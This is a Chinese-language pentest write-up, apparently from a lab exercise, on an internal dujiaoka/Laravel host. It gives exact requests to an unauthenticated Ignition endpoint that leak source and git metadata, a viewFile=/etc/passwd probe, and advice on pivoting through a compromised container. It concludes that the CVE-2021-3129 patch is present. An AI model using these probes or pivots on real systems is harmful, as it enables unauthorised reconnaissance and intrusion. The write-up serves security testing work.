# 内网 dujiaoka：未鉴权 /_ignition/execute-solution 泄露源码片段与 git 元数据（并证 CVE-2021-3129 不适用）

## 前置
- 只能从内网访问（本例经 session_id=1 的 EasyImage 容器横向到 172.18.0.15:80；平台直连被 403 "is ban"）
- 零账号/零 Cookie；目标 Laravel 6.20.42 + PHP 7.4.34-dev + vendor/facade/ignition（dujiaoka 2.0.5）

## 步骤

1) 组件在线
```
GET /_ignition/health-check
→ 200  {"can_execute_commands":true}
```

2) 路由真实注册（含阴性对照）
```
GET /_ignition/execute-solution
→ 405 + allow: POST + "The GET method is not supported for this route. Supported methods: POST."
GET /_ignition/zzzrandom123
→ 404   （排除 /_ignition/* 前缀泛兜底）
```

3) 主判据：缺参 POST 触发完整调试页
```
POST /_ignition/execute-solution
Content-Type: application/json
Accept: application/json

{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{}}
→ 500，约 576700B Ignition 调试页
```

从页面中提取到的内容：
- `stacktrace[].code_snippet`：`DujiaoSystem.php` 完整 18 行源码
- `stacktrace[].code_snippet`：`MakeViewVariableOptionalSolution.php` 第 54–104 行
- `context.git`：`commit dc53741e…`、`tag 2.0.5`、`remote git@github.com:assimon/dujiaoka.git`、`isDirty=true`
- `context.env`：仅 4 项（无 DB_/REDIS_/APP_KEY）
- 框架/PHP 精确版本：Laravel 6.20.42 / PHP 7.4.34-dev

4) 同批源码片段给出的关键结论（别跳过）
`isSafePath()` 的实现强制要求 `.blade.php` 后缀：
```php
public static function isSafePath(string $path): bool
{
    if (! Str::endsWith($path, '.blade.php')) {
        return false;
    }
    ...
}
```
这是 CVE-2021-3129 的官方补丁点，在本实例上**在位**。
⇒ 该站即使 Ignition 未鉴权，也**不能**沿 CVE-2021-3129 链读取/写入任意文件；只报信息泄露。

5) 边界复核（可选）
传 `viewFile=/etc/passwd` 或 nonexistent.txt：返回 200 + `Content-Length: 0` 空体，
说明 `MakeViewVariableOptionalSolution` 在 token_get_all 比对失败后提前 return false，
`file_get_contents` / `file_put_contents` 未执行，链未打通。

## 判据
- 405 + allow: POST + 同前缀随机 404 ⇒ 路由真实注册（不是前缀兜底）
- 500 + 数十万字节 + `application_path` / `framework_version` / `git.*` / `code_snippet` ⇒ APP_DEBUG=true 且对外渲染调试页，信息泄露成立
- `stacktrace[].code_snippet` 能读到 `isSafePath()` 源码 ⇒ 可直接判定 CVE-2021-3129 补丁在位，不必再跑日志投毒四步

## 常见失败原因
- 平台/公网直连得到 403 "is ban" → 该实例只在内网可达，先做横向（EasyImage/容器网段），不要在外网侧反复重试
- 405 但同前缀随机路径也 405 ⇒ 反向代理把整段兜到应用，405 无判据价值
- 500 但 body 是通用 Whoops 页 ⇒ 不是 Ignition 版式（区分 vendor/facade/ignition 与 spatie/laravel-ignition）
- 想直接上 CVE-2021-3129 payload：先读 `code_snippet`，若 `isSafePath` 强制 `.blade.php` 则整条链不成立
- `context.env` 只有 4 项 ⇒ 别按"能拿 APP_KEY/DB 密码"来定级